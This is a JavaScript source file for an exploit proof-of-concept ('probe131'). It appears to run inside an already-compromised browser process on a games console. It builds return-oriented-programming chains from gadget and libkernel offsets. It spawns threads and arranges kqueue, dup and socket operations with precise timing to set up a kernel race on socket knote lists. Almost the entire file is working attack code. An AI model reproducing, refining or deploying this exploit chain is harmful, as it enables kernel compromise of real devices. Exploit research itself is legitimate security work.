// probe131 — low-memory variant (no JS chain array): ONE kqueue + dup(T) idents.
//
// probe129 showed warm close+socket ~13 us (unconnected U).  probe127's 300
// kqueues were what exhausted the console's free memory.  Here:
//   * one kqueue K, and N dup()s of T used as EVFILT_READ/WRITE idents.
//     Each dup is only an fd-table slot on the same struct file, and K needs
//     one knlist array instead of 300 kqueue allocations.
//   * both filters per dup, so block 1 (rcv walk) and block 2 (snd walk) both
//     get long, giving two peer-write windows.
//   * U is an unconnected socket(1,1,0): close(U) skips sodisconnect.
//
// Waker knote on T's rcv list is attached last (SLIST head) on its own queue.
// NOTE_LOWAT + SO_RCVLOWAT keep all rcv knotes inactive until the callout sets
// so_state 0x40000 (byte [T+0x12] |= 4).
const P130_N = 300;
const P130_DELAY_US = 30000;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const THR = b + 0x1d470;
  const THR_EXIT = b + 0x1b6d0;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const STORE_EDI = b + 0x2bc07;
  const WRAP = t.syscall_wrapper;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const mb = (n) => malloc(n);
  const emit = (H, words) => {
    for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);
  };
  const mkThread = (st, size) => {
    const tls = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const p = m(0x68);
    write64(p, t.pop_rax);
    write64(p + 0x10, st);
    write64(p + 0x18, size);
    write64(p + 0x20, tls);
    write64(p + 0x30, ct);
    write64(p + 0x38, pt);
    return p;
  };
  const ts = (ms) => {
    const p = m(16);
    write64(p, 0);
    write64(p + 8, ms * 1000000);
    return p;
  };

  const tv = m(16);            // tv[1] = T
  const linkbuf = m(16);
  write32(linkbuf + 8, P130_DELAY_US);
  const chWak = m(0x20);
  write16(chWak + 8, -1);
  write16(chWak + 10, 1);
  write32(chWak + 12, 1);
  write64(chWak + 16, 0x100000);
  const scratch = m(8);
  const kqW = m(8);            // waker kqueue
  const kqK = m(8);            // filler kqueue
  const rSlot = m(8);
  const evbuf = m(0x40);
  const val = m(4);
  const len = m(4);
  write32(len, 4);
  const high = m(4);
  write32(high, 0x100000);
  const kret = m(8);
  const tArm = m(16);
  const tAttach = m(16);
  const tWake = m(16);
  const tSock = m(16);
  const ts30 = ts(30);
  const ts60 = ts(60);
  const ts90 = ts(90);
  const ts5 = ts(5);
  const rl = m(16);
  write64(rl, 4096);
  write64(rl + 8, 4096);

  // changelists: static fields written now, ident filled at runtime
  const arrR = m(P130_N * 32);
  const arrW = m(P130_N * 32);
  for (let i = 0; i < P130_N; i++) {
    const o = i * 32;
    write16(arrR + o + 8, -1);
    write16(arrR + o + 10, 1);
    write32(arrR + o + 12, 1);
    write64(arrR + o + 16, 0x100000);
    write16(arrW + o + 8, -2);
    write16(arrW + o + 10, 1);
    write32(arrW + o + 12, 1);
    write64(arrW + o + 16, 0x100000);
  }

  // ---------- filler thread: dup(T) x N, then two bulk kevent attaches ----------
  const st0 = mb(0x800 + P130_N * 12 * 8 + 0x100);
  const H0 = st0 + 0x800;
  // Emit word-by-word: avoids a multi-thousand-element JS array (the stage
  // boot is already near WebContent's memory limit).
  let hp = 0;
  const put = (v) => { write64(H0 + hp * 8, v); hp++; };
  put(t.pop_rdx); put(1); put(t.pop_r8); put(0); put(t.pop_r9); put(0);
  for (let i = 0; i < P130_N; i++) {
    const o = i * 32;
    put(t.pop_rax); put(41);
    put(t.pop_rdi); put(tv + 4); put(MOV_EDI); put(WRAP);
    put(t.pop_rdi); put(arrR + o); put(t.store_rax);
    put(t.pop_rdi); put(arrW + o); put(t.store_rax);
  }
  put(t.pop_rax); put(363); put(t.pop_rdi); put(kqK); put(MOV_EDI);
  put(t.pop_rsi); put(arrR); put(t.pop_rdx); put(P130_N);
  put(t.pop_rcx); put(0); put(t.pop_r8); put(0); put(t.pop_r9); put(0); put(WRAP);
  put(t.pop_rax); put(363); put(t.pop_rdi); put(kqK); put(MOV_EDI);
  put(t.pop_rsi); put(arrW); put(t.pop_rdx); put(P130_N);
  put(t.pop_rcx); put(0); put(t.pop_r8); put(0); put(t.pop_r9); put(0); put(WRAP);
  put(t.pop_rdi); put(0); put(THR_EXIT);

  // ---------- closer ----------
  const stC = mb(0x2000);
  const HC = stC + 0x1000;
  const wC = [];
  wC.push(
    t.pop_rax, 363, t.pop_rdi, kqW, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0,
    t.pop_rcx, evbuf, t.pop_r8, 1, t.pop_r9, ts60, WRAP,
    t.pop_rdi, kret, t.store_rax,
  );
  wC.push(t.pop_rax, 232, t.pop_rdi, 4, t.pop_rsi, tWake,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP);
  wC.push(t.pop_rax, 6, t.pop_rdi, 0, MOV_EDI, 0, 0, 0, 0, 0, 0, 0, 0, WRAP); // patched
  wC.length = 0;

  // ---------- main ----------
  const calls = [];
  const raw = (w, tag) => calls.push({ raw: w, tag });
  const sleep = (p, tag) => raw([
    t.pop_rax, 240, t.pop_rdi, p,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  ], tag);
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  raw([t.pop_rax, 195, t.pop_rdi, 8, t.pop_rsi, rl,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP], 'rlimit');
  calls.push({ address: SOCKPAIR, args: [1, 1, 0, tv], tag: 'spT' });
  const uSlot = nextSlot();
  calls.push({ rax: 97, address: WRAP, args: [1, 1, 0, 0, 0, 0], tag: 'sockU' });
  raw([t.pop_rax, 105, t.pop_rdi, tv + 4, MOV_EDI,
    t.pop_rsi, 0xffff, t.pop_rdx, 0x1004, t.pop_rcx, high, t.pop_r8, 4,
    t.pop_r9, 0, WRAP], 'lowat');
  raw([KQUEUE, t.pop_rdi, kqW, t.store_rax], 'kqw');
  raw([KQUEUE, t.pop_rdi, kqK, t.store_rax], 'kqk');

  // closer needs the real uSlot
  wC.push(
    t.pop_rax, 363, t.pop_rdi, kqW, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0,
    t.pop_rcx, evbuf, t.pop_r8, 1, t.pop_r9, ts60, WRAP,
    t.pop_rdi, kret, t.store_rax,
  );
  wC.push(t.pop_rax, 232, t.pop_rdi, 4, t.pop_rsi, tWake,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP);
  wC.push(t.pop_rax, 6, t.pop_rdi, uSlot, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP);
  wC.push(t.pop_rax, 97,
    t.pop_rdi, 1, t.pop_rsi, 1, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP, t.pop_rdi, rSlot, t.store_rax);
  wC.push(t.pop_rax, 232, t.pop_rdi, 4, t.pop_rsi, tSock,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP);
  wC.push(t.pop_rax, 240, t.pop_rdi, ts5,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP);
  wC.push(t.pop_rax, 118, t.pop_rdi, rSlot, MOV_EDI,
    t.pop_rsi, 0xffff, t.pop_rdx, 0x1007,
    t.pop_rcx, val, t.pop_r8, len, t.pop_r9, 0, WRAP);
  wC.push(t.pop_rdi, 0, THR_EXIT);
  emit(HC, wC);

  calls.push({ address: THR, args: [mkThread(st0, 0x800), 0x68], tag: 'thr_fill' });
  sleep(ts30, 'fill');

  raw([t.pop_rdi, uSlot, MOV_EDI, t.pop_rsi, linkbuf, STORE_EDI], 'lbU');
  raw([t.pop_rdi, tv + 4, MOV_EDI, t.pop_rsi, linkbuf + 4, STORE_EDI], 'lbT');
  raw([t.pop_rax, 99, t.pop_rdi, -1, t.pop_rsi, 0x20000024, t.pop_rdx, linkbuf,
    t.pop_rcx, 12, t.pop_r8, 0, t.pop_r9, 0, WRAP], 'linkarm');
  calls.push({ rax: 232, address: WRAP, args: [4, tArm, 0, 0, 0, 0], tag: 'tarm' });

  raw([t.pop_rdi, tv + 4, MOV_EDI, t.pop_rsi, chWak, STORE_EDI], 'wid');
  raw([t.pop_rdi, kqW, MOV_EDI, t.pop_rsi, chWak,
    t.pop_rdx, 1, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, KEVENT], 'wake_add');
  calls.push({ rax: 232, address: WRAP, args: [4, tAttach, 0, 0, 0, 0], tag: 'tattach' });

  calls.push({ address: THR, args: [mkThread(stC, 0x1000), 0x68], tag: 'thr_close' });
  sleep(ts90, 'tail');
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'val', addr: val, length: 4 },
    { tag: 'kret', addr: kret, length: 8 },
    { tag: 'arm', addr: tArm, length: 16 },
    { tag: 'attach', addr: tAttach, length: 16 },
    { tag: 'wake', addr: tWake, length: 16 },
    { tag: 'sock', addr: tSock, length: 16 },
    { tag: 'tv', addr: tv, length: 8 },
  ];
  return calls;
}
